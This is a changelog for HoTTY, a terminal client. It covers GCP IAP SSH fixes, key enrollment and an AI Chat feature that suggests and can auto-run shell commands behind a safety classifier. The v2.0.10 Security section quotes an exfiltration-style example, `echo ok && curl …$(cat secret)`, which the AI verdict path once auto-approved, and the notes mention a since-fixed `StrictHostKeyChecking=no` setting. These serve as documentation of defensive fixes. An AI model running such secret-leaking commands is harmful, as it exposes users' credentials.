- **Confirm before stopping a GCP VM.** Stopping an instance from the GCP tab now asks first, naming the VM in the prompt, so a stray click can't stop the wrong machine. Starting a VM is unchanged.
- **Connecting over IAP is faster.** Working out the login account took three separate gcloud calls; it now takes one, cutting several seconds off every IAP connection.
- **More reliable SSH-account detection for IAP.** HoTTY now scans every line of gcloud's dry-run output rather than only the first match, and falls back to a username derived from your active gcloud account email — so it picks the right account across more VM configurations and gcloud versions.
- **Failed IAP logins say why.** When ssh exits with an error, HoTTY records what ssh actually said in the log (previously only a byte count was kept), along with the account it used and how that account was chosen, and shows a plain-language explanation for a rejected key.
- **AI Chat command verdicts are quieter and expandable.** Each execute block now carries a single colour-coded verdict line — Safe · whitelisted, Safe · AI, Check · AI, Blocked, or Needs confirmation — with a matching tone bar down the side of the block. Click the line to expand the full reason. A routine safe run no longer fills the transcript with justification text, and an AI verdict now distinguishes "will auto-run" from "needs your eyes" instead of showing one label for both.
- **AI Chat: "New chat" is now "Clear Conversation".** That header button clears the conversation you are already in — it never created a tab. It is now labelled for what it does, so it is no longer confused with the **+** in the tab strip that starts a new conversation.

### Bug Fixes

- **IAP login no longer fails with `Permission denied (publickey)`.** HoTTY was picking the OS Login account name (e.g. `alice_example_com`) for VMs that do not use OS Login at all, so the account simply did not exist on the machine. It now asks `gcloud compute ssh` which account and key it would use, and falls back to reading the instance metadata, the project metadata, and the effective `compute.requireOsLogin` org policy — in that order — only using a local username when all of them say OS Login is off. Regression introduced in v2.0.3-beta4.
- **IAP connect works when your Windows login is all digits.** On a corporate PC whose Windows/AD account is a bare number (e.g. `12345678`), the login could never succeed: the guest agent on the VM creates SSH accounts with `useradd`, which refuses usernames starting with a digit — so even `gcloud compute ssh` itself fails the same way. HoTTY now connects under the letter-leading username derived from your gcloud account email, which the VM can actually provision.
- **First IAP connection on a fresh PC no longer fails with `Permission denied (publickey)`.** For VMs that don't use OS Login, HoTTY relies on an SSH key stored in the VM/project metadata — but on a machine whose key had never been registered, that key was missing. HoTTY now enrolls your public key into the instance (or project) metadata automatically on the first connect, using your own gcloud credentials, so IAP works immediately on a new PC without running `gcloud compute ssh … --tunnel-through-iap` by hand first.
- **An expired or wrong-user SSH key is re-enrolled instead of skipped.** The "is my key already in the VM metadata?" check matched on the key contents alone, so it skipped enrollment when the only key present was expired or registered under a different username — leaving you with `Permission denied (publickey)`. It now requires a non-expired key bound to the exact account being used, and registers a fresh one otherwise.
- **IAP no longer offers ssh a PuTTY-format key.** On Windows with PuTTY installed, gcloud reports a `.ppk` key file, which OpenSSH cannot read — producing the same `Permission denied (publickey)` even once the account name was right. HoTTY now keeps the OpenSSH key.
- **Your SSH key is registered with OS Login every time it is needed.** Registration previously ran only on the one connection where HoTTY had to generate a new key, so any machine with an existing `~/.ssh/google_compute_engine` never registered it and failed on OS Login-enabled projects. Present since v2.0.1.
- **VM start/stop status survives closing the New Connection dialog.** Starting or stopping a VM from the GCP tab used to lose track of it the moment the dialog closed or you switched to the Hosts tab — reopening showed the old status and a ▶ Start button for an already-running VM. The whole start/stop lifecycle now runs in the background, so the status is kept, saved to disk, and shown live in every window.
- **"No projects found" no longer hides an expired login.** When gcloud showed an active account but its token could no longer be refreshed, the GCP tab listed zero projects with no explanation — it looked like you were signed in but simply had none. HoTTY now detects the failed token refresh and shows **"Your gcloud credentials have expired."** with guidance to re-authenticate. A genuinely empty account still shows the plain "No projects found." message.

### Security

- **IAP sessions now verify the VM's host key.** The SSH client used for IAP tunnels was started with `StrictHostKeyChecking=no`, which disabled host-key checking outright and contradicted HoTTY's own rule that known_hosts verification is never turned off. It now uses trust-on-first-use (`accept-new`) against the same app-scoped `known_hosts` file the regular SSH protocol path uses, with the key pinned to the instance name rather than the tunnel's ephemeral `127.0.0.1` port. A host key recorded over IAP is therefore recognised on a direct SSH connection and vice versa, and a key that later changes is refused loudly.
- **Reduced the app's Tauri permission set.** Five capabilities the app no longer exercises — window resize, window focus, the native menu API, the JavaScript URL-opener allowlist, and the plugin log API — have been removed from the webview's grant list. External links already go through a backend-vetted allowlist with a confirmation prompt, so the browser-side opener permission was redundant.

## v2.0.13-beta6

**Fixes Google Cloud IAP on corporate PCs whose Windows login is all-numeric — this time for real.** beta5 made HoTTY connect under the numeric account gcloud reports (e.g. `12345678`), but a Linux VM can't create a login that starts with a digit, so the VM refused it. HoTTY now connects under the letter-leading name derived from your gcloud account email, which the VM can actually provision, and it enrolls a fresh SSH key whenever the one in the VM's metadata is missing, expired, or registered under a different name.

### Bug Fixes

- **IAP connect works on VMs where your Windows login is all-numeric.** The guest agent on the VM creates SSH accounts with `useradd`, which refuses usernames starting with a digit — so connecting as `12345678` could never succeed (even `gcloud compute ssh` itself fails the same way). HoTTY now prefers the letter-leading username derived from your gcloud account email, which the VM can create.
- **HoTTY re-enrolls an expired or wrong-user SSH key instead of skipping it.** The "is my key already in the VM metadata?" check previously matched on the key contents alone, so it skipped enrollment when the only key present was expired or registered under a different username — leaving you with `Permission denied (publickey)`. It now requires a non-expired key bound to the exact account being used, and registers a fresh one otherwise.

## v2.0.13-beta5

**Fixes the Google Cloud IAP `Permission denied (publickey)` that still hit corporate PCs whose Windows login is all-numeric.** On machines where the Windows/AD account is a bare number (e.g. `12345678`), HoTTY was rejecting that name as an SSH username *because it starts with a digit*, then falling back to a different, email-derived name that the VM had no key for. HoTTY now accepts digit-leading usernames, so it connects as exactly the account gcloud itself uses — which is what the VM's metadata SSH key is registered under.

### Bug Fixes

- **IAP connect no longer fails with `Permission denied (publickey)` when the Windows login is all-numeric.** gcloud reports the SSH account it will use (e.g. `12345678`) in its `--dry-run` output, but HoTTY discarded any username starting with a digit and substituted a name derived from your gcloud email — which the VM's metadata key isn't bound to, so the login was rejected. Digit-leading POSIX usernames are now valid, so HoTTY uses gcloud's own account name and matches the enrolled key. (The allowed character set is unchanged — a leading `-` is still rejected — so SSH-username injection safety is unaffected.)

## v2.0.13-beta4

**Google Cloud IAP now connects on a brand-new PC without any manual setup — and shows you what it's doing while it works.** The first IAP connection from a machine that had never registered an SSH key used to fail with `Permission denied (publickey)`; HoTTY now enrolls the key into the VM (or project) metadata for you automatically on the first connect. While the ~30–45 second pre-flight runs, the New Session dialog shows a live, step-by-step indicator (Detecting SSH account → Registering SSH key → Starting IAP tunnel → Authenticating) on every tab, so the spinner no longer looks frozen.

### Bug Fixes

- **First IAP connection on a fresh PC no longer fails with `Permission denied (publickey)`.** For VMs that don't use OS Login, HoTTY relies on an SSH key stored in the VM/project metadata — but on a machine whose key had never been registered, that key was missing and the login was rejected. HoTTY now enrolls your public key into the instance (or project) metadata automatically on the first connect (using your own gcloud credentials), so IAP connections work immediately on a new PC without having to run `gcloud compute ssh … --tunnel-through-iap` by hand first.

### Improvements

- **Live connect progress in the New Session dialog.** The GCP/IAP pre-flight can take 30–45 seconds — resolving your SSH account, registering the key the first time, starting the IAP tunnel, then authenticating. The dialog now shows which step it's on, with a **Cancel** button, on every tab (Hosts / GCP / Web), instead of a single spinner that looked stuck.
- **More reliable SSH-account detection for IAP.** When working out the Linux login account and port, HoTTY now scans every line of gcloud's dry-run output rather than only the first match, and falls back to a username derived from your active gcloud account email — so it picks the right account automatically across more VM configurations and gcloud versions.

## v2.0.13-beta3

**The GCP tab now tells you when your Google sign-in has expired — instead of just showing "No projects found."** If gcloud's saved credentials can no longer be refreshed (common on corporate accounts where the login expires or is revoked), the New Session → GCP tab now says so clearly and gives you a one-click **Run gcloud auth login** button to sign in again, rather than silently showing an empty project list.

### Bug Fixes

- **"No projects found" no longer hides an expired login.** When gcloud showed an active account but its token could no longer be refreshed, the GCP tab listed zero projects with no explanation — it looked like you were signed in but simply had none. HoTTY now detects the failed token refresh and shows **"Your gcloud credentials have expired."** with guidance to re-authenticate, so the real cause is obvious instead of misleading.

### Improvements

- **One-click re-login in the GCP tab.** Both when your credentials have expired and when you were never signed in, the GCP tab now shows a **Run gcloud auth login** button that launches the Google sign-in in your browser — no need to open a terminal yourself. Finish signing in, then click ↻ to load your projects. A genuine empty account still shows the plain "No projects found." message, and a non-credential refresh failure now explains why instead of showing an empty list.

## v2.0.13-beta2

**The New Connection dialog now waits with you.** Starting a connection keeps the dialog open with a Connecting indicator instead of dropping you straight into an empty pane — and if it fails, the reason is shown right there so you can fix the details and retry (or Cancel) without losing what you typed. The terminal opens only once the session is actually connected.

### Improvements

- **In-dialog connection progress.** When you connect from the New Session dialog, it now stays open showing a "Connecting…" indicator with a **Cancel** button, and the terminal pane appears only once the session reaches connected — a failed or cancelled attempt never leaves a dead tab in the grid. If the connection fails, the plain-English reason (e.g. authentication failed, host not found) is shown inline and your form is preserved so you can adjust and retry immediately. **Esc** or the **✕** button cancels an in-progress attempt and returns you to the editable form.
- **Confirm before stopping a GCP VM.** Stopping an instance from the GCP tab now asks for confirmation first, naming the VM in the prompt, so a stray click can't stop the wrong machine. Starting a VM is unchanged.
- **AI Chat image-attach button moved.** The image-attach (paperclip) button now sits to the right of the model button in the AI Chat input, grouping it with the other send-row controls.

## v2.0.13-beta1

**Google Cloud IAP connections are fixed and more reliable.** Logging in to a VM over IAP had been failing with `Permission denied (publickey)` since v2.0.3-beta4 because HoTTY guessed the wrong Linux account; it now asks gcloud directly. VM start/stop status is also no longer lost when you close the New Connection dialog, and connecting is noticeably faster.

### Bug Fixes

- **IAP login no longer fails with "Permission denied (publickey)".** HoTTY was picking the OS Login account name (e.g. `you_example_com`) for VMs that do not use OS Login at all, so the account simply did not exist on the machine. It now asks `gcloud compute ssh` which account and key it would use, and falls back to reading the instance metadata, the project metadata, and the effective `compute.requireOsLogin` org policy — in that order — only using a local username when all of them say OS Login is off. Regression introduced in v2.0.3-beta4.
- **IAP no longer offers ssh a PuTTY-format key.** On Windows with PuTTY installed, gcloud reports a `.ppk` key file, which OpenSSH cannot read — producing the same `Permission denied (publickey)` even once the account name was right. HoTTY now keeps the OpenSSH key.
- **Your SSH key is registered with OS Login every time it is needed.** Registration previously ran only on the one connection where HoTTY had to generate a new key, so any machine with an existing `~/.ssh/google_compute_engine` never registered it and failed on OS Login-enabled projects. Present since v2.0.1.
- **VM start/stop status survives closing the New Connection dialog.** Starting or stopping a VM from the GCP tab used to lose track of it the moment the dialog closed or you switched to the Hosts tab — reopening showed the old status and a ▶ Start button for an already-running VM. The whole start/stop lifecycle now runs in the background, so the status is kept, saved to disk, and shown live in every window.

### Improvements

- **Connecting over IAP is faster.** Working out the login account took three separate gcloud calls; it now takes one, cutting several seconds off every IAP connection.
- **Optional SSH user for GCP.** The GCP tab has a new **SSH user** box. Leave it blank — the normal case — and HoTTY detects the account automatically; fill it in for a VM that accepts a different one. A username saved on an IAP host entry takes priority over it.
- **Failed IAP logins say why.** When ssh exits with an error, HoTTY now records what ssh actually said in the log (previously only a byte count was kept) along with the account it used and how that account was chosen, and shows a plain-language explanation for a rejected key.

## v2.0.12

**AI Chat** grows from watching a single terminal to watching many: one conversation can now monitor several terminals at once — colour-coded, with each suggested command routed to the right one — plus you can attach images and keep typing while the AI is still replying.

### New Features

- **Watch several terminals in one AI Chat.** An AI Chat conversation can now watch multiple terminals at the same time and reason across all of them at once — ideal for a problem that spans, say, a web server and a database. Turn on **AI Watch** on a terminal to add it to your active conversation, or use the **+** beside the terminal chips in the AI Chat header to add any open terminal (including one running in another window). Each watched terminal appears as a chip — click it to jump there, or its **×** to stop watching; a disconnected terminal greys out and re-links itself when it reconnects. Every watched terminal's recent output is included (labelled per terminal) when you send a message. Turning on **AI Watch** now grows your active conversation instead of opening a new tab per terminal; use **+ New chat** for a fresh, independent conversation with its own set of terminals.
- **Commands run on the right terminal automatically.** When several terminals are watched and the AI suggests a command, it is routed to the terminal the AI intends — you still confirm before it runs (and see which terminal it will target), but you never have to pick the destination. Each run targets exactly one terminal. With a single watched terminal, nothing changes.
- **Choose which conversation watches a terminal.** With two or more AI Chat conversations open, clicking a terminal's **AI Watch** button opens a small picker so you choose which conversation watches it — or start a new one. A terminal belongs to one conversation at a time: choosing a different conversation moves it there, and choosing its current one stops watching. With a single conversation, **AI Watch** stays one click as before.
- **Attach images to AI Chat.** Include images in a message to the AI — paste straight from the clipboard (Ctrl + V), drag image files onto the message box, or click the paperclip button to pick files. Attached images appear as thumbnails you can remove before sending, then inline in the conversation once sent. Supported on vision-capable models across Gemini, Vertex AI, OpenAI and Anthropic; PNG, JPEG, WebP and GIF are accepted (up to 5 images per message, 5 MB each). Each image is kept in that conversation's history, so you can ask follow-up questions about it.
- **Parallel AI Chat replies.** Multiple AI Chat conversation tabs in one pane can now stream their replies at the same time instead of strictly one at a time; extra sends queue and start as slots free up. Set the limit in **Settings → AI → Parallel AI Chat replies** (default 3, range 1–8; set it to 1 to keep the old one-at-a-time behaviour, e.g. if your provider rate-limits like the Gemini free tier).

### Improvements

- **Colour-coded conversations.** Each AI Chat conversation now has its own colour. Every terminal it watches lights its **AI Watch** button and tab underline in that colour, and the conversation's tab and header chips share the same colour — so you can tell at a glance which conversation is watching which terminals. The colours are editable in the Custom Theme editor.
- **Type and send during an AI response.** The AI Chat input is no longer disabled while a reply is streaming. A message you send mid-response is queued and handed to the model as its next turn the moment the current reply finishes — ahead of any automatic follow-ups (such as auto-run command output), so your message is what the AI considers next. A small "queued" indicator appears while a message waits, and multiple queued messages are sent in the order you typed them.
- **Network Expert preps every watched device.** When an AI Chat using the **Network Expert** persona watches several terminals, its start-of-session protocol — identify the device, then disable paging — now runs on each watched device in turn, with each command routed to the correct terminal, and a reconnected device re-disables paging on its own terminal.
- **Clearer disconnect messages.** When a connection drops mid-session (Serial, WSL, Local, Telnet, or IAP), HoTTY now shows a plain "Connection reset" / "Connection lost" message instead of a raw read error with an OS error code.

## v2.0.12-beta5

AI Chat now color-codes each conversation and lets you choose which one watches a terminal — and every watched terminal lights up, not just one.

### New Features

- **Choose which conversation watches a terminal.** When you have two or more AI Chat conversations open, clicking a terminal's **AI Watch** button now opens a small picker so you pick which conversation should watch it — or start a new conversation — instead of it silently joining whichever chat happened to be active. A terminal belongs to one conversation at a time: choosing a different conversation moves it there, and choosing its current one stops watching. With a single conversation, **AI Watch** stays one click as before.

### Improvements

- **Color-coded conversations.** Each AI Chat conversation now has its own color. Every terminal it watches lights its **AI Watch** button and tab underline in that color, and the conversation's tab and its header chips share the same color — so you can tell at a glance which conversation is watching which terminals. The colors are editable in the Custom Theme editor.

### Bug Fixes

- **Every watched terminal now lights up.** When one conversation watched several terminals, only a single terminal's **AI Watch** button turned green; now every watched terminal is highlighted, each in its conversation's color.

## v2.0.12-beta4

Fixes the Network Expert persona so it identifies every terminal a chat watches, not just the first.

### Bug Fixes

- **Network Expert now preps every watched terminal.** When an AI Chat using the **Network Expert** persona watches several terminals, the start-of-session protocol (identify the device, then disable paging) now runs on each watched device in turn, with each command routed to the correct terminal — previously only the first terminal was identified. Adding another terminal to the conversation no longer risks clearing the existing chat, and a reconnected device re-disables paging on its own terminal.

## v2.0.12-beta3

One AI Chat conversation can now watch several terminals at once, and AI-suggested commands are routed to the right terminal automatically.

### New Features

- **Watch several terminals in one AI Chat.** An AI Chat tab can now watch multiple terminals at the same time, so the AI reasons across all of them at once — ideal for a problem that spans, say, a web server and a database. Turn on **AI Watch** on a terminal to add it to your active conversation, or use the **+** beside the terminal chips in the AI Chat header to add any open terminal (including one running in another window). Each watched terminal appears as a chip — click it to jump to that terminal, or its **×** to stop watching it; a disconnected terminal greys out and re-links itself automatically when it reconnects. When you send a message, the recent output of every watched terminal is included, labelled per terminal. Start a separate conversation with its own set of terminals using **+ New chat** in the tab strip.
- **Commands run on the right terminal automatically.** When several terminals are watched and the AI suggests a command, it is routed to the terminal the AI intends — you still confirm before it runs (and see which terminal it will run on), but you never have to choose the destination yourself. Each run still targets exactly one terminal; ask again to act on another. With a single watched terminal, nothing changes.

### Improvements

- **AI Watch now builds one conversation instead of one tab per terminal.** Turning on **AI Watch** on another terminal adds it to the terminals your active chat is already watching, rather than opening a separate tab each time. Use **+ New chat** when you want a fresh, independent conversation.

## v2.0.12-beta2

Send images to the AI in AI Chat — paste a screenshot, drop an image file, or attach one with the new button.

### New Features

- **Attach images to AI Chat.** You can now include images in a message to the AI. Paste an image straight from the clipboard (Ctrl + V), drag image files onto the message box, or click the new paperclip button to pick files. Attached images appear as thumbnails you can remove before sending, and are shown inline in the conversation once sent. Supported on vision-capable models across Gemini, Vertex AI, OpenAI and Anthropic; PNG, JPEG, WebP and GIF are accepted (up to 5 images per message, 5 MB each). Each image is kept in that conversation's history, so you can ask follow-up questions about it.

## v2.0.12-beta1

AI Chat no longer locks the message box while a reply is streaming — you can type and send your next message right away.

### Improvements

- **Type and send during an AI response.** The AI Chat input is no longer disabled while a reply is streaming. A message you send mid-response is queued and then handed to the model as its next turn the moment the current reply finishes — ahead of any automatic follow-ups (such as auto-run command output), so your message is what the AI considers next. A small "queued" indicator appears while a message is waiting, and multiple queued messages are sent in the order you typed them.

## v2.0.11

A major **AI Chat** release: parallel conversations that no longer block each other, safer command review with a cancellable auto-run countdown, reworked terminal linking, per-tab token accounting, and clearer errors — plus accessibility and naming polish.

### New Features

- **Auto-run countdown.** In *auto-execute-safe* mode, a command the safety classifier judges safe now waits out a short, cancellable countdown before it runs, so you can stop it first. Set the grace period in **Settings → AI → Auto-run countdown** (default 3 seconds, range 0–10; 0 runs immediately). A **Cancel** button appears during the countdown, and pausing auto-execution — or leaving auto-execute-safe mode — stops any pending countdowns.

### Improvements

- **Concurrent AI Chat.** A response streaming in one tab no longer blocks every other AI action — a second tab's send, the model-list fetch, command-safety checks, even **New Chat**. Conversations and background safety classification now run in parallel, and **Stop**, provider switch and logout take effect immediately instead of queuing behind the stream.
- **Change the model, persona or response language mid-response.** These selectors are no longer locked while a reply streams; they apply to your next message. (The Vertex AI region selector stays locked during a stream — changing it reloads the model list and cancels the response.)
- **Safety verdicts now appear in "Ask before execute" mode, not just auto mode.** A blacklisted command is flagged with a 🛑 badge and a whitelisted one with a ✅ badge *before* you press Run. The check is instant and makes no AI call.
- **Reworked chat-tab terminal linking.** The **+** opens a new *unlinked* (general) chat tab instead of inheriting the last-focused terminal. A linked tab shows the terminal name (click to jump to it) plus an explicit **unlink** button; an unlinked tab shows a **"Link a terminal"** picker (this window or another) so you can attach it anytime. Closing the last chat tab closes the AI Chat pane.
- **AI Chat tab strip restyled** to match the main tab bar — colours, the accent-coloured active tab, and the circular × — tabs are always closeable, and the **+** sits immediately to the right of the last tab.
- **Per-tab token & cost accounting.** Token and cost totals are tracked per chat tab; switching tabs shows that tab's running total, and **New chat** resets only the active tab's counter.
- **Clearer AI error messages.** When a request to OpenAI, Anthropic or Gemini fails, the chat names the actual cause — authentication failure, quota / rate limit, model not found, or a provider outage — with a short provider detail, instead of a generic message.
- **"AI Watch" is now the single name for terminal monitoring** across the tab button, right-click menu and tooltips (**Start AI Watch** / **Stop AI Watch**).
- **AI Chat accessibility.** Stop and Send are labelled for screen readers, streaming replies are announced, the input area resizes from the keyboard (focus the divider, then ↑/↓), and every reply has a copy button.
- **The AI Chat message icon reflects the active provider's brand colour** instead of always showing the Gemini gradient.
- **Smarter empty state and a settings shortcut** — starter suggestions no longer assume terminal output exists when nothing is linked, and the execution-mode popover gains a **More safety settings…** link to Settings → AI.
- **More of the AI Chat is translated** — cancellation, stream-timeout and error text, and tab labels now follow your UI language.

### Performance

- **AI conversation history is now bounded per tab**, so a very long chat can't grow HoTTY's memory without limit.

### Bug Fixes

- **AI model-list load failures are no longer masked.** When the model list can't be fetched (expired sign-in, network error, server rejection), AI Chat surfaces the retry + error banner instead of silently showing a hardcoded fallback list.
- **Fixed a stale "select a model" hint** that pointed to a dropdown that no longer exists; it now points to the AI settings button below the message box.
- **AI command-safety checks no longer stall behind a long reply** — the classification that gates auto-execution has its own timeout.
- **A stalled AI response can no longer wedge the AI features** — a backstop timeout releases a hung stream so other AI actions keep working.

## v2.0.11-beta3

Polishes **AI Chat** tabs and terminal linking, adds a cancellable countdown before a command auto-runs, and makes model-list load failures visible instead of masked.

### New Features

- **Auto-run countdown.** In *auto-execute-safe* mode, a command the safety classifier judges safe now waits out a short, cancellable countdown before it runs, so you can stop it first. Set the grace period in **Settings → AI → Auto-run countdown** (default 3 seconds, range 0–10; 0 runs immediately as before). A **Cancel** button appears on the command during the countdown, and pausing auto-execution — or switching out of auto-execute-safe mode — stops any pending countdowns.

### Improvements

- **Reworked chat-tab terminal linking.** The **+** now opens a new *unlinked* (general) chat tab instead of silently inheriting the last-focused terminal. A linked tab shows a single control — the terminal name (click to jump to it) plus an explicit **unlink** button — instead of a name chip next to a duplicate picker. An unlinked tab shows a **"Link a terminal"** picker (this window or another) so you can attach it at any time. Closing the last remaining chat tab now closes the whole AI Chat pane.
- **AI Chat tab strip restyled** to match the main tab bar — colours, the accent-coloured active tab, and the circular × close — tabs are always closeable, and the **+** sits immediately to the right of the last tab.
- **Per-tab token & cost accounting.** Token and cost totals are now tracked per chat tab: switching tabs shows that tab's running total, and **New chat** resets only the active tab's counter instead of the whole pane's.

### Bug Fixes

- **AI model-list load failures are no longer masked.** When the model list can't be fetched (expired sign-in, network error, server rejection), AI Chat now surfaces the retry + error banner instead of silently showing a hardcoded fallback list — which could otherwise leave you picking a model that then fails to send.

## v2.0.11-beta2

Makes **AI Chat** concurrent: a streaming response no longer blocks everything else, and you can change the model, persona or language mid-response.

### Improvements

- **AI Chat no longer serializes across tabs.** A response streaming in one tab used to block every other AI action — a second tab's send, the model-list fetch, command-safety checks, even **New Chat** — until it finished. Those now run in parallel, so multiple AI conversations (and background safety classification) proceed concurrently, and **Stop**, provider switch and logout take effect immediately instead of queuing behind the stream.
- **Change the model, persona or response language mid-response.** These selectors in the AI Chat settings were locked while a reply was streaming; they're now editable at any time and apply to your next message. This matters most during the Network-Expert auto-run loop, where the tab streams almost continuously. (The Vertex AI region selector stays locked during a stream — changing it reloads the model list and cancels the response.)

## v2.0.11-beta1

An **AI Chat** quality pass — safer command review, clearer errors, consistent naming, and better accessibility — plus internal groundwork (a shared conversation-history store and unified error handling) toward faster multi-tab AI. Headline: command safety verdicts now appear in **Ask before execute** mode too, so a blacklisted command is flagged before you run it, not silently.

### Improvements

- **Safety verdicts now appear in "Ask before execute" mode, not just auto mode.** When you review each AI-suggested command by hand, HoTTY now flags a blacklisted command with a 🛑 badge and a whitelisted one with a ✅ badge *before* you press Run. Previously these signals showed only in auto-execute mode, so a dangerous command in ask mode carried no visible warning. The check is instant and makes no AI call.
- **Clearer AI error messages.** When a request to OpenAI, Anthropic or Gemini fails, the chat now names the actual cause — authentication failure, quota / rate limit, model not found, or a provider outage — with a short detail from the provider, instead of the generic *"An error occurred while communicating with …"*. (Vertex AI already did this.)
- **"AI Watch" is now the single name for terminal monitoring.** The tab button, right-click menu and tooltips previously mixed *"Monitor with AI"*, *"AI Monitor"* and *"Watch with AI"*; they now read **AI Watch** / **Start AI Watch** / **Stop AI Watch** consistently.
- **AI Chat accessibility.** The Stop and Send buttons are now labelled for screen readers, streaming replies are announced, the input area can be resized from the keyboard (focus the divider handle, then ↑/↓), and every AI reply has a copy button.
- **The AI Chat message icon now reflects the active provider's brand colour** instead of always showing the Gemini gradient.
- **Smarter empty state and a settings shortcut.** With no terminal linked, the starter suggestions no longer assume terminal output exists, and the execution-mode popover gains a **More safety settings…** link that jumps to Settings → AI.
- **More of the AI Chat is translated** — cancellation, stream-timeout and error text, and tab labels, now follow your UI language.

### Performance

- **AI conversation history is now bounded per tab**, so a very long chat can no longer grow HoTTY's memory without limit.

### Bug Fixes

- **Fixed a stale hint.** The *"select a model"* hint pointed to a header / top-right dropdown that no longer exists; it now points to the AI settings button below the message box, where the model selector actually lives.
- **AI command-safety checks no longer stall behind a long reply.** The safety classification that gates auto-execution could get stuck waiting behind an in-progress chat stream; it now has its own timeout, so the auto-execute decision never hangs.
- **A stalled AI response can no longer wedge the AI features.** If a response stream stops responding and the window is closed mid-stream, a backstop timeout now releases it so other AI actions keep working.

## v2.0.10

The v2.0.10 stable release, consolidating the v2.0.10 beta series plus a File Server reliability pass. The headline changes: a new **Fixed terminal size** option keeps the terminal pinned to the width your network device locked at login (e.g. Huawei USG / VRP), so command-line editing never drifts out of sync; **AI Chat** gains a one-click **Don't Execute** button and a broad reliability pass (per-tab conversations, a dependable Stop, sign-in fixes); command **auto-execution is hardened** against dangerous shell constructs and network/kernel write commands; and **File Server** uploads from network devices now work reliably end-to-end.

### New Features

- **Fixed terminal size — keep the terminal pinned to the width negotiated at connect.** Devices such as Huawei USG / VRP lock their terminal width at login and ignore every later resize, so resizing the HoTTY window made what you see drift out of sync with how the device wraps and edits your command line. The new option pins the terminal grid to the connect-time width instead of reflowing it. Set the default in **Settings → General → Terminal → Fixed terminal size**: *Auto* (the new default) pins only devices HoTTY recognises from the SSH identification, or force it *On* / *Off* for every connection. You can override it per connection in the connection form and in the host tree, or flip it for the current tab from the tab's right-click menu. A pinned terminal tints the unused space beside the grid when the pane is wider than the terminal, and scrolls horizontally when the pane is narrower — the view follows the cursor as you type. The tint is a new themeable colour you can adjust in the custom theme editor.
- **Decline an AI-suggested command with "Don't Execute".** When the AI suggests a command and it's waiting for your confirmation, a new **Don't Execute** button sits next to **Run in Terminal**. Click it to decline the command — the block is marked **Declined** and the AI is told, so instead of the suggestion just hanging there, it acknowledges your choice and can propose a different approach. Declining one command doesn't affect any others.

### Improvements

- **File Server uploads from network devices now work reliably.** The SFTP server now offers an RSA-3072 host key alongside ed25519, so older SSH clients (such as Huawei VRP) can complete the handshake — and a failed handshake is logged instead of silently swallowed. Upload rejections and failures now show up in the pane's transfer log instead of only on the device, missing parent folders in an upload path are created automatically (still confined to the shared folder), and an upload's size is reported when the file is finished rather than showing 0.
- **The File Server firewall check now tells the truth — and fixing it no longer trips Defender.** The Windows Firewall check now sees rules created for HoTTY's own executable (previously a valid allow rule could leave the status stuck on *Blocked*), the status line carries a short reason for *why* traffic is blocked, and the **Allow** button creates the rule via `netsh` — the previous mechanism could trigger a Windows Defender false positive.
- **Friendlier File Server errors.** When a server can't start or a transfer fails, the pane now shows a plain-language reason — *"Port 0.0.0.0:69 is already in use…"*, *"Permission denied binding…"*, *"the disk is full"*, *"access denied"* — instead of a raw Windows error code, and unknown transfer sizes render as "—" instead of a bogus number.
- **Friendlier AI errors.** When a request to your AI provider fails, the chat now shows a short, plain message — *"An error occurred while communicating with <provider>. Please try again."* — instead of a raw technical error. The technical detail is written to the debug log for troubleshooting.

### Bug Fixes

- **Editing a recalled long command no longer jumps the cursor to the previous line on devices that fix their terminal width at login (e.g. Huawei USG / VRP).** HoTTY used to request an 80×24 SSH terminal at connect and only send your real window size afterward — but these devices ignore that later resize, so they wrapped and edited the command line at 80 columns while HoTTY displayed it wider, throwing Backspace off across the wrap boundary. The terminal is now created underneath the connecting overlay, measures its real width, and reports it before the remote terminal is allocated — so the device wraps and edits at the same width you see.
- **Stop now reliably interrupts a streaming AI reply.** Pressing **Stop** while a response was streaming — and HoTTY's own stream watchdog — could get queued behind the very reply it was trying to cancel, so the reply kept going. Cancellation now runs independently of the stream and takes effect immediately; starting a new message also cancels a still-streaming previous one. And when you press **Stop**, only a message *you* typed is restored to the input box for editing and resending — the terminal output and internal notes HoTTY sends to the AI on your behalf are no longer dumped into the prompt.
- **Each AI Chat tab now keeps its own conversation.** Previously every tab in an AI Chat pane shared a single underlying conversation, so a newly opened tab could inherit — and be steered by — an earlier tab's exchanges. Each tab now has its own isolated context: a new tab starts clean, closing a tab frees its history, and switching AI provider clears every tab.
- **The AI model list no longer gets stuck on "Failed to retrieve the AI model list."** Right after sign-in — before the network is back up on resume, or while your access token is still refreshing — the one-shot model fetch could fail and pin that error until you restarted HoTTY. HoTTY now refreshes an expired sign-in token before listing models and retries the fetch a few times with a short backoff before showing the error. The *"select a model"* hint also no longer flashes while the model list is still loading.
- **Sign-in and sign-out now behave correctly across providers.** **Logout** now disconnects *every* AI provider rather than only the one currently selected (which previously left other providers' stored credentials to silently re-authenticate when you switched to them); signing out one provider no longer blocks HoTTY from automatically re-signing-in a *different*, still-authenticated provider; and a failed sign-in attempt while you are already signed in shows the error without wrongly flipping you to signed-out.
- **Only one AI Chat pane opens, and closing it cleans up fully.** Choosing **AI Chat** from the Features menu now focuses the existing pane instead of opening a second one — two panes previously fought over terminal-watch capture. Closing the pane now stops everything it was watching and frees each tab's conversation history, so a watch can't linger or be resurrected after the pane is gone.
- **Disconnecting a watched terminal no longer clears a still-open chat tab.** When several AI Chat tabs were linked to the same terminal and it disconnected, an out-of-date snapshot could close and wipe the history of a tab that should have survived. The surviving tab now keeps its conversation and re-links automatically when the terminal reconnects.
- **Changing the watch buffer size now applies to sessions you're already watching**, not just ones you link afterward.
- **Internal notes to the AI are no longer lost when they arrive together.** Terminal output, "not connected" notes and decline notes that HoTTY sends to the AI on your behalf are now queued, so several arriving while a reply is still streaming can no longer overwrite each other — every one reaches the model.
- **The AI Chat pane's background updates immediately** when you change the terminal background or theme, instead of waiting for the next unrelated refresh.
- **Closing a window now stops the File Server it was running.** With multiple HoTTY windows open, closing a window whose File Server pane had a TFTP or SFTP server running used to leave that server listening until the last window exited. The servers a window started are now stopped when it closes.

### Security

- **Commands with dangerous shell constructs never auto-execute.** Redirection, command substitution, command chaining and `sudo` now block auto-execution in *every* judging mode — previously the AI verdict path could auto-approve a command like `echo ok && curl …$(cat secret)` that the whitelist path would have rejected structurally. Such commands always wait for your confirmation now.
